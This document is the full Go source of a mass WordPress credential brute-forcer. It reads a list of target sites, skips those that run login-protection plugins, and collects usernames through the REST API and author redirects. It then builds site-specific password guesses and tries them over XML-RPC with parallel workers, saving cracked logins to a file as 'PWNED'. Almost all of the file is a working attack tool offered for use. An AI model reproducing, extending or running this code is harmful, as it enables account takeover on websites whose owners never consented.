package main

import (
	"bufio"
	"bytes"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

// ANSI Color Codes for Hacker Vibe
const (
	ColorReset  = "\033[0m"
	ColorRed    = "\033[31m"
	ColorGreen  = "\033[32m"
	ColorYellow = "\033[33m"
	ColorBlue   = "\033[34m"
	ColorCyan   = "\033[36m"
	ColorWhite  = "\033[37m"
	ColorBold   = "\033[1m"
)

// Global counters and state
var (
	successCount atomic.Int32
	skipCount    atomic.Int32
	deadCount    atomic.Int32
	totalSites   int
	processed    atomic.Int32

	// Site-wise tracking
	currentSiteInfo atomic.Value // Stores CurrentSiteProgress
	siteProgresses  sync.Map     // Map[siteURL]*SiteProgress
)

// Current site progress information
type CurrentSiteProgress struct {
	URL      string
	Status   string
	Username string
	Attempt  int
	Total    int
}

// Site progress tracker
type SiteProgress struct {
	URL       string
	Status    string
	Username  string
	Attempt   int
	Total     int
	Mutex     sync.Mutex
	StartTime time.Time
}

// Configuration
type Config struct {
	SitesFile  string
	PassFile   string
	Threads    int
	Verbose    bool
	OutputFile string
}

// Site information
type SiteInfo struct {
	URL       string
	Live      bool
	HasXMLRPC bool
	Users     []string
	Passwords []string
	Result    string
	Error     string
}

// Password generator with macros
type PasswordGenerator struct {
	Macros map[string]func(string, string) string
}

func NewPasswordGenerator() *PasswordGenerator {
	pg := &PasswordGenerator{
		Macros: make(map[string]func(string, string) string),
	}

	pg.initMacros()
	return pg
}

func (pg *PasswordGenerator) initMacros() {
	pg.Macros["[WPLOGIN]"] = func(siteURL, username string) string {
		return username
	}

	pg.Macros["[DDOMAIN]"] = func(siteURL, username string) string {
		return extractDomain(siteURL)
	}

	pg.Macros["[DOMAIN]"] = func(siteURL, username string) string {
		domain := extractDomain(siteURL)
		parts := strings.Split(domain, ".")
		if len(parts) > 0 {
			return parts[0]
		}
		return domain
	}

	pg.Macros["[UPPERALL]"] = func(siteURL, input string) string {
		return strings.ToUpper(input)
	}

	pg.Macros["[LOWERALL]"] = func(siteURL, input string) string {
		return strings.ToLower(input)
	}

	pg.Macros["[UPPERONE]"] = func(siteURL, input string) string {
		if len(input) > 0 {
			return strings.ToUpper(string(input[0])) + strings.ToLower(input[1:])
		}
		return input
	}

	pg.Macros["[LOWERONE]"] = func(siteURL, input string) string {
		if len(input) > 0 {
			return strings.ToLower(string(input[0])) + input[1:]
		}
		return input
	}

	pg.Macros["[UPPERLOGIN]"] = func(siteURL, username string) string {
		if len(username) > 0 {
			return strings.ToUpper(string(username[0])) + strings.ToLower(username[1:])
		}
		return username
	}

	pg.Macros["[AZDOMAIN]"] = func(siteURL, username string) string {
		domain := extractDomain(siteURL)
		reg := regexp.MustCompile(`[^a-zA-Z0-9]`)
		return reg.ReplaceAllString(domain, "")
	}

	pg.Macros["[REVERSE]"] = func(siteURL, input string) string {
		return reverseString(input)
	}
}

func extractDomain(urlStr string) string {
	if !strings.Contains(urlStr, "://") {
		urlStr = "http://" + urlStr
	}

	u, err := url.Parse(urlStr)
	if err != nil {
		urlStr = strings.TrimPrefix(urlStr, "http://")
		urlStr = strings.TrimPrefix(urlStr, "https://")
		urlStr = strings.TrimPrefix(urlStr, "www.")

		if idx := strings.Index(urlStr, "/"); idx != -1 {
			return urlStr[:idx]
		}
		return urlStr
	}

	host := u.Hostname()
	host = strings.TrimPrefix(host, "www.")
	return host
}

func reverseString(s string) string {
	runes := []rune(s)
	for i, j := 0, len(runes)-1; i < j; i, j = i+1, j-1 {
		runes[i], runes[j] = runes[j], runes[i]
	}
	return string(runes)
}

func (pg *PasswordGenerator) GeneratePassword(basePassword, siteURL, username string) string {
	processedPass := basePassword

	for macro, processor := range pg.Macros {
		if strings.Contains(processedPass, macro) {
			result := processor(siteURL, username)
			processedPass = strings.ReplaceAll(processedPass, macro, result)
		}
	}

	return processedPass
}

func createHTTPClient() *http.Client {
	transport := &http.Transport{
		TLSClientConfig: &tls.Config{
			InsecureSkipVerify: true,
		},
		MaxIdleConns:        100,
		MaxIdleConnsPerHost: 100,
		IdleConnTimeout:     30 * time.Second,
	}

	return &http.Client{
		Transport: transport,
		Timeout:   10 * time.Second,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
}

func updateSiteProgress(siteURL, status, username string, attempt, total int) {
	if prog, ok := siteProgresses.Load(siteURL); ok {
		progress := prog.(*SiteProgress)
		progress.Mutex.Lock()
		progress.Status = status
		progress.Username = username
		progress.Attempt = attempt
		progress.Total = total
		progress.Mutex.Unlock()

		currentSiteInfo.Store(CurrentSiteProgress{
			URL:      siteURL,
			Status:   status,
			Username: username,
			Attempt:  attempt,
			Total:    total,
		})
	}
}

func checkSiteLive(siteURL string) (bool, string) {
	updateSiteProgress(siteURL, "Checking Live...", "", 0, 0)

	client := createHTTPClient()
	originalURL := siteURL

	if !strings.HasPrefix(siteURL, "http") {
		// Try http first
		siteURL = "http://" + siteURL
	}

	req, err := http.NewRequest("HEAD", siteURL, nil)
	if err != nil {
		return false, ""
	}

	req.Header.Set("User-Agent", "Mozilla/5.0")

	resp, err := client.Do(req)
	if err != nil {
		if strings.HasPrefix(siteURL, "http://") {
			httpsURL := strings.Replace(siteURL, "http://", "https://", 1)
			req2, _ := http.NewRequest("HEAD", httpsURL, nil)
			req2.Header.Set("User-Agent", "Mozilla/5.0")
			resp2, err2 := client.Do(req2)
			if err2 == nil {
				resp2.Body.Close()
				if resp2.StatusCode < 500 {
					return true, httpsURL
				}
			}
		}
		return false, ""
	}
	defer resp.Body.Close()

	return resp.StatusCode < 500, originalURL
}

func checkSecurityPlugins(siteURL string) bool {
	updateSiteProgress(siteURL, "Detecting WAF...", "", 0, 0)

	blockingPlugins := []string{
		"loginizer", "wordfence", "ithemes-security", "all-in-one-wp-security",
		"sucuri", "bulletproof-security", "security-ninja", "wp-cerber",
		"wps-hide-login", "limit-login-attempts", "disable-xml-rpc",
	}

	client := createHTTPClient()

	robotsURL := strings.TrimSuffix(siteURL, "/") + "/robots.txt"
	req, err := http.NewRequest("GET", robotsURL, nil)
	if err == nil {
		resp, err := client.Do(req)
		if err == nil {
			body, _ := io.ReadAll(resp.Body)
			resp.Body.Close()
			content := strings.ToLower(string(body))

			for _, plugin := range blockingPlugins {
				if strings.Contains(content, plugin) {
					return true
				}
			}
		}
	}

	pluginsURL := strings.TrimSuffix(siteURL, "/") + "/wp-content/plugins/"
	req2, err := http.NewRequest("GET", pluginsURL, nil)
	if err == nil {
		req2.Header.Set("User-Agent", "Mozilla/5.0")
		resp, err := client.Do(req2)
		if err == nil {
			body, _ := io.ReadAll(resp.Body)
			resp.Body.Close()
			content := strings.ToLower(string(body))

			for _, plugin := range blockingPlugins {
				if strings.Contains(content, plugin) {
					return true
				}
			}
		}
	}

	return false
}

func checkXMLRPC(siteURL string) bool {
	updateSiteProgress(siteURL, "Checking XMLRPC...", "", 0, 0)

	xmlrpcURL := strings.TrimSuffix(siteURL, "/") + "/xmlrpc.php"
	client := createHTTPClient()

	req, err := http.NewRequest("GET", xmlrpcURL, nil)
	if err != nil {
		return false
	}

	resp, err := client.Do(req)
	if err != nil {
		return false
	}
	defer resp.Body.Close()

	body, _ := io.ReadAll(resp.Body)
	content := string(body)

	return resp.StatusCode == 405 || strings.Contains(content, "XML-RPC server accepts POST requests only")
}

func extractUsernames(siteURL string) []string {
	updateSiteProgress(siteURL, "Enumerating Users...", "", 0, 0)

	client := createHTTPClient()
	usernames := make(map[string]bool)

	endpoints := []string{
		"/wp-json/wp/v2/users",
		"/wp-json/wp/v2/users?per_page=100",
		"/index.php?rest_route=/wp/v2/users",
	}

	for _, endpoint := range endpoints {
		url := strings.TrimSuffix(siteURL, "/") + endpoint

		req, _ := http.NewRequest("GET", url, nil)
		req.Header.Set("Accept", "application/json")

		resp, err := client.Do(req)
		if err != nil {
			continue
		}

		if resp.StatusCode == 200 {
			body, _ := io.ReadAll(resp.Body)
			resp.Body.Close()

			var users []struct {
				Slug string `json:"slug"`
				Name string `json:"name"`
			}

			if json.Unmarshal(body, &users) == nil {
				for _, user := range users {
					if user.Slug != "" {
						usernames[user.Slug] = true
					}
				}
				break
			}
		}
		resp.Body.Close()
	}

	// Try author enumeration
	for i := 1; i <= 10; i++ {
		authorURL := fmt.Sprintf("%s/?author=%d", strings.TrimSuffix(siteURL, "/"), i)

		noRedirectClient := &http.Client{
			Timeout: 5 * time.Second,
			CheckRedirect: func(req *http.Request, via []*http.Request) error {
				return http.ErrUseLastResponse
			},
		}

		req, _ := http.NewRequest("GET", authorURL, nil)
		resp, err := noRedirectClient.Do(req)
		if err != nil {
			continue
		}

		if resp.StatusCode == 301 || resp.StatusCode == 302 {
			location := resp.Header.Get("Location")
			if location != "" && strings.Contains(location, "/author/") {
				parts := strings.Split(location, "/author/")
				if len(parts) > 1 {
					username := strings.Trim(parts[1], "/")
					if idx := strings.Index(username, "?"); idx != -1 {
						username = username[:idx]
					}
					if username != "" {
						usernames[username] = true
					}
				}
			}
		}
		resp.Body.Close()
		time.Sleep(50 * time.Millisecond)
	}

	var result []string
	for username := range usernames {
		result = append(result, username)
	}

	return result
}

func generatePasswords(basePasswords []string, siteURL string, usernames []string) []string {
	updateSiteProgress(siteURL, "Generating Wordlist...", "", 0, 0)

	pg := NewPasswordGenerator()
	allPasswords := make(map[string]bool)

	for _, username := range usernames {
		for _, basePass := range basePasswords {
			generated := pg.GeneratePassword(basePass, siteURL, username)
			if generated != "" {
				allPasswords[generated] = true
			}
		}
	}

	var passwordList []string
	for pass := range allPasswords {
		passwordList = append(passwordList, pass)
	}

	return passwordList
}

func testXMLRPCLogin(siteURL, username, password string) (bool, error) {
	xmlrpcURL := strings.TrimSuffix(siteURL, "/") + "/xmlrpc.php"

	xmlBody := fmt.Sprintf(`<?xml version="1.0" encoding="UTF-8"?>
<methodCall>
<methodName>wp.getUsersBlogs</methodName>
<params>
<param><value><string>%s</string></value></param>
<param><value><string>%s</string></value></param>
</params>
</methodCall>`, username, password)

	client := createHTTPClient()
	req, err := http.NewRequest("POST", xmlrpcURL, bytes.NewBufferString(xmlBody))
	if err != nil {
		return false, err
	}

	req.Header.Set("Content-Type", "text/xml")
	req.Header.Set("User-Agent", "Mozilla/5.0")

	resp, err := client.Do(req)
	if err != nil {
		return false, err
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return false, err
	}

	bodyStr := string(body)

	if strings.Contains(bodyStr, "<fault>") ||
		strings.Contains(bodyStr, "Incorrect username or password") ||
		strings.Contains(bodyStr, "403") {
		return false, nil
	}

	if strings.Contains(bodyStr, "<struct>") ||
		strings.Contains(bodyStr, "blogid") ||
		strings.Contains(bodyStr, "blogName") {
		return true, nil
	}

	return false, nil
}

// Bruteforce worker
type BruteforceWorker struct {
	ID      int
	Jobs    chan BruteforceJob
	Results chan BruteforceResult
	Wg      *sync.WaitGroup
	SiteURL string
}

type BruteforceJob struct {
	Username string
	Password string
	Attempt  int
	Total    int
}

type BruteforceResult struct {
	Success  bool
	Username string
	Password string
	Error    error
}

func (w *BruteforceWorker) Start() {
	defer w.Wg.Done()

	for job := range w.Jobs {
		// Update progress for this specific worker
		if prog, ok := siteProgresses.Load(w.SiteURL); ok {
			progress := prog.(*SiteProgress)
			progress.Mutex.Lock()
			progress.Username = job.Username
			progress.Attempt = job.Attempt
			progress.Total = job.Total
			progress.Mutex.Unlock()
		}

		success, err := testXMLRPCLogin(w.SiteURL, job.Username, job.Password)

		w.Results <- BruteforceResult{
			Success:  success,
			Username: job.Username,
			Password: job.Password,
			Error:    err,
		}
	}
}

// Save usernames to file
func saveUsernames(siteURL string, usernames []string) {
	// Create usernames directory if not exists
	os.MkdirAll("usernames", 0755)

	// Save to site-specific file
	siteFilename := "usernames/" + strings.ReplaceAll(strings.ReplaceAll(siteURL, "://", "_"), "/", "_") + ".txt"
	siteFile, err := os.Create(siteFilename)
	if err == nil {
		defer siteFile.Close()
		for _, username := range usernames {
			siteFile.WriteString(username + "\n")
		}
	}

	// Save to usernames_final.txt (append, remove duplicates)
	finalFile, err := os.OpenFile("usernames/usernames_final.txt", os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err == nil {
		defer finalFile.Close()

		// Read existing usernames
		existing := make(map[string]bool)
		if data, err := os.ReadFile("usernames/usernames_final.txt"); err == nil {
			lines := strings.Split(string(data), "\n")
			for _, line := range lines {
				if line != "" {
					existing[line] = true
				}
			}
		}

		// Append new usernames
		for _, username := range usernames {
			if !existing[username] {
				finalFile.WriteString(username + "\n")
			}
		}
	}
}

// Save passwords to file
func savePasswords(siteURL string, passwords []string) {
	// Create passwords directory if not exists
	os.MkdirAll("passwords", 0755)

	// Save to site-specific file
	siteFilename := "passwords/" + strings.ReplaceAll(strings.ReplaceAll(siteURL, "://", "_"), "/", "_") + ".txt"
	siteFile, err := os.Create(siteFilename)
	if err == nil {
		defer siteFile.Close()
		for _, password := range passwords {
			siteFile.WriteString(password + "\n")
		}
	}
}

// Clean up temporary files
func cleanupSiteFiles(siteURL string) {
	// Remove site-specific username file
	usernameFile := "usernames/" + strings.ReplaceAll(strings.ReplaceAll(siteURL, "://", "_"), "/", "_") + ".txt"
	os.Remove(usernameFile)

	// Remove site-specific password file
	passwordFile := "passwords/" + strings.ReplaceAll(strings.ReplaceAll(siteURL, "://", "_"), "/", "_") + ".txt"
	os.Remove(passwordFile)
}

// Process site sequentially (without threads)
func processSiteSequentially(siteURL string, basePasswords []string, results chan<- *SiteInfo, threads int) {
	// Initialize site progress
	progress := &SiteProgress{
		URL:       siteURL,
		StartTime: time.Now(),
	}
	siteProgresses.Store(siteURL, progress)

	siteInfo := &SiteInfo{URL: siteURL}

	// Step 1: Check if site is live
	updateSiteProgress(siteURL, "Checking Live...", "", 0, 0)
	live, liveURL := checkSiteLive(siteURL)
	if !live {
		siteInfo.Error = "Site Dead"
		deadCount.Add(1)
		results <- siteInfo
		processed.Add(1)
		siteProgresses.Delete(siteURL)
		return
	}
	siteURL = liveURL

	// Step 2: Check security plugins
	updateSiteProgress(siteURL, "Detecting WAF...", "", 0, 0)
	if checkSecurityPlugins(siteURL) {
		siteInfo.Error = "WAF Detected"
		skipCount.Add(1)
		results <- siteInfo
		processed.Add(1)
		siteProgresses.Delete(siteURL)
		return
	}

	// Step 3: Check XML-RPC
	updateSiteProgress(siteURL, "Checking XMLRPC...", "", 0, 0)
	if !checkXMLRPC(siteURL) {
		siteInfo.Error = "No XMLRPC"
		skipCount.Add(1)
		results <- siteInfo
		processed.Add(1)
		siteProgresses.Delete(siteURL)
		return
	}

	// Step 4: Extract usernames (sequential)
	updateSiteProgress(siteURL, "Enumerating Users...", "", 0, 0)
	usernames := extractUsernames(siteURL)
	if len(usernames) == 0 {
		siteInfo.Error = "No Users Found"
		skipCount.Add(1)
		results <- siteInfo
		processed.Add(1)
		siteProgresses.Delete(siteURL)
		return
	}
	siteInfo.Users = usernames

	// Step 5: Save usernames to files
	saveUsernames(siteURL, usernames)

	// Step 6: Generate passwords (sequential)
	updateSiteProgress(siteURL, "Generating Wordlist...", "", 0, 0)
	passwordList := generatePasswords(basePasswords, siteURL, usernames)
	if len(passwordList) == 0 {
		siteInfo.Error = "No Passwords"
		skipCount.Add(1)
		results <- siteInfo
		processed.Add(1)
		cleanupSiteFiles(siteURL)
		siteProgresses.Delete(siteURL)
		return
	}
	siteInfo.Passwords = passwordList

	// Step 7: Save passwords to file
	savePasswords(siteURL, passwordList)

	// Step 8: Bruteforce with threadpool
	updateSiteProgress(siteURL, "CRACKING", "", 0, 0)

	// Create bruteforce jobs
	totalAttempts := len(usernames) * len(passwordList)
	jobs := make(chan BruteforceJob, totalAttempts)
	bruteforceResults := make(chan BruteforceResult, totalAttempts)

	var wg sync.WaitGroup

	// Start bruteforce workers
	workerCount := threads
	if workerCount > len(passwordList) {
		workerCount = len(passwordList)
	}

	for i := 0; i < workerCount; i++ {
		wg.Add(1)
		worker := &BruteforceWorker{
			ID:      i + 1,
			Jobs:    jobs,
			Results: bruteforceResults,
			Wg:      &wg,
			SiteURL: siteURL,
		}
		go worker.Start()
	}

	// Send jobs to workers - ONE USERNAME AT A TIME
	currentAttempt := 0
	successFound := false

	for _, username := range usernames {
		if successFound {
			break
		}

		// Test all passwords for this username
		for _, password := range passwordList {
			if successFound {
				break
			}

			currentAttempt++
			jobs <- BruteforceJob{
				Username: username,
				Password: password,
				Attempt:  currentAttempt,
				Total:    totalAttempts,
			}

			// Rate limiting for job submission
			if currentAttempt%20 == 0 {
				time.Sleep(50 * time.Millisecond)
			}
		}

		// Check results for this username before moving to next
		if !successFound {
			// Wait for all current jobs to complete
			time.Sleep(100 * time.Millisecond)
		}
	}
	close(jobs)

	// Wait for workers and collect results
	go func() {
		wg.Wait()
		close(bruteforceResults)
	}()

	// Process bruteforce results
	found := false
	var foundUsername, foundPassword string

	for result := range bruteforceResults {
		if result.Success {
			found = true
			foundUsername = result.Username
			foundPassword = result.Password
			successFound = true
			break
		}
	}

	if found {
		siteInfo.Result = fmt.Sprintf("%s/wp-login.php#%s@%s", siteURL, foundUsername, foundPassword)
		successCount.Add(1)
		updateSiteProgress(siteURL, "PWNED", foundUsername, totalAttempts, totalAttempts)
	} else {
		siteInfo.Error = "Failed"
		updateSiteProgress(siteURL, "FAILED", "", totalAttempts, totalAttempts)
	}

	// Step 9: Clean up temporary files
	cleanupSiteFiles(siteURL)

	results <- siteInfo
	processed.Add(1)
	siteProgresses.Delete(siteURL)
}

func displayUI() {
	ticker := time.NewTicker(500 * time.Millisecond)
	defer ticker.Stop()

	fmt.Println() // Empty line after header

	// Initial clear
	fmt.Print("\033[J")

	for range ticker.C {
		processedCount := processed.Load()
		if processedCount >= int32(totalSites) {
			break
		}

		// Clear screen from line 4 onwards
		fmt.Print("\033[4;0H\033[J")

		// Collect all active site progresses
		var activeSites []string
		siteProgresses.Range(func(key, value interface{}) bool {
			progress := value.(*SiteProgress)
			progress.Mutex.Lock()

			var statusLine string
			if progress.Status == "PWNED" {
				statusLine = fmt.Sprintf("%s[+] PWNED:%s %s %s[%s:%s]", ColorGreen, ColorReset, progress.URL, ColorBold, progress.Username, ColorReset)
			} else if progress.Status == "CRACKING" && progress.Username != "" {
				statusLine = fmt.Sprintf("%s[*] CRACKING:%s %s %s[%s - %d/%d]", ColorCyan, ColorReset, progress.URL, ColorYellow, progress.Username, progress.Attempt, progress.Total)
			} else if progress.Status == "FAILED" || progress.Status == "Site Dead" {
				statusLine = fmt.Sprintf("%s[-] %s:%s %s", ColorRed, progress.Status, ColorReset, progress.URL)
			} else {
				statusLine = fmt.Sprintf("%s[*] INFO:%s %s [%s]", ColorBlue, ColorReset, progress.URL, progress.Status)
			}

			activeSites = append(activeSites, statusLine)
			progress.Mutex.Unlock()
			return true
		})

		// Print all active sites
		for _, line := range activeSites {
			fmt.Println(line)
		}

		// Print status line
		progressPercent := float64(processedCount) / float64(totalSites) * 100
		statusLine := fmt.Sprintf("\n%s[ WORDPRESS ] >> PWNED: %d | SKIP: %d | DEAD: %d | PROG: %d/%d (%.1f%%)%s",
			ColorBold+ColorGreen,
			successCount.Load(), skipCount.Load(), deadCount.Load(),
			processedCount, totalSites, progressPercent,
			ColorReset)

		fmt.Println(statusLine)

		// Move cursor to fixed position for next update
		fmt.Print("\033[4;0H")
	}

	// Final clear
	fmt.Print("\033[J")
}

func saveResult(result string, outputFile string) {
	file, err := os.OpenFile(outputFile, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer file.Close()

	writer := bufio.NewWriter(file)
	writer.WriteString(result + "\n")
	writer.Flush()
}

func main() {
	// Parse arguments
	if len(os.Args) < 7 {
		fmt.Printf("%sUsage: ./brute -l sites.txt -p passwords.txt -o results.txt -t 10%s\n", ColorCyan, ColorReset)
		fmt.Println("Options:")
		fmt.Println("  -l FILE    List of sites")
		fmt.Println("  -p FILE    Password wordlist")
		fmt.Println("  -o FILE    Output file")
		fmt.Println("  -t NUM     Thread count (for bruteforce only)")
		os.Exit(1)
	}

	var config Config
	for i := 1; i < len(os.Args); i++ {
		switch os.Args[i] {
		case "-l":
			if i+1 < len(os.Args) {
				config.SitesFile = os.Args[i+1]
				i++
			}
		case "-p":
			if i+1 < len(os.Args) {
				config.PassFile = os.Args[i+1]
				i++
			}
		case "-o":
			if i+1 < len(os.Args) {
				config.OutputFile = os.Args[i+1]
				i++
			}
		case "-t":
			if i+1 < len(os.Args) {
				fmt.Sscanf(os.Args[i+1], "%d", &config.Threads)
				i++
			}
		}
	}

	// Validate
	if config.SitesFile == "" || config.PassFile == "" || config.OutputFile == "" {
		fmt.Printf("%s[!] Error: Missing required arguments%s\n", ColorRed, ColorReset)
		os.Exit(1)
	}
	if config.Threads == 0 {
		config.Threads = 10
	}

	// Create necessary directories
	os.MkdirAll("usernames", 0755)
	os.MkdirAll("passwords", 0755)

	// Read sites
	sitesFile, err := os.Open(config.SitesFile)
	if err != nil {
		fmt.Printf("%s[!] Error opening sites file: %v%s\n", ColorRed, err, ColorReset)
		os.Exit(1)
	}
	defer sitesFile.Close()

	var sites []string
	scanner := bufio.NewScanner(sitesFile)
	for scanner.Scan() {
		site := strings.TrimSpace(scanner.Text())
		if site != "" {
			sites = append(sites, site)
		}
	}

	// Read passwords
	passFile, err := os.Open(config.PassFile)
	if err != nil {
		fmt.Printf("%s[!] Error opening passwords file: %v%s\n", ColorRed, err, ColorReset)
		os.Exit(1)
	}
	defer passFile.Close()

	var passwords []string
	scanner = bufio.NewScanner(passFile)
	for scanner.Scan() {
		pass := strings.TrimSpace(scanner.Text())
		if pass != "" {
			passwords = append(passwords, pass)
		}
	}

	totalSites = len(sites)

	// Clear screen and show header
	fmt.Print("\033[H\033[2J")
	fmt.Printf("%s[+] WORDPRESS BRUTEFORCE v2.0%s\n", ColorBold+ColorGreen, ColorReset)
	fmt.Printf("%s[+] Coded By: @l1ackerronin%s\n", ColorCyan, ColorReset)
	fmt.Println("===============================")
	fmt.Printf("[*] Sites Loaded: %d\n", len(sites))
	fmt.Printf("[*] Passwords Loaded: %d\n", len(passwords))
	fmt.Printf("[*] Threads: %d\n", config.Threads)

	// Start UI display
	go displayUI()

	// Process sites sequentially (one at a time)
	results := make(chan *SiteInfo, len(sites))

	// Sequential processing loop
	go func() {
		for _, site := range sites {
			processSiteSequentially(site, passwords, results, config.Threads)
		}
		close(results)
	}()

	// Process results
	for result := range results {
		if result.Result != "" {
			saveResult(result.Result, config.OutputFile)
			fmt.Printf("\n%s[+] PWNED: %s%s\n", ColorBold+ColorGreen, result.Result, ColorReset)
		}
	}

	// Final summary
	fmt.Printf("\n%s[ REPORT ] FINAL SUMMARY%s\n", ColorBold+ColorCyan, ColorReset)
	fmt.Println("========================")
	fmt.Printf("[*] Total Sites: %d\n", totalSites)
	fmt.Printf("%s[+] Pwned: %d%s\n", ColorGreen, successCount.Load(), ColorReset)
	fmt.Printf("%s[-] Skipped: %d%s\n", ColorYellow, skipCount.Load(), ColorReset)
	fmt.Printf("%s[!] Dead: %d%s\n", ColorRed, deadCount.Load(), ColorReset)

	if successCount.Load() > 0 {
		fmt.Printf("\n%s[+] Successful logins saved to: %s%s\n", ColorGreen, config.OutputFile, ColorReset)
	}

	fmt.Printf("[*] Usernames saved to: usernames/usernames_final.txt\n")
	fmt.Printf("[*] Temporary files cleaned up\n")
	fmt.Printf("\n%s[+] DONE.%s\n", ColorBold+ColorGreen, ColorReset)
}
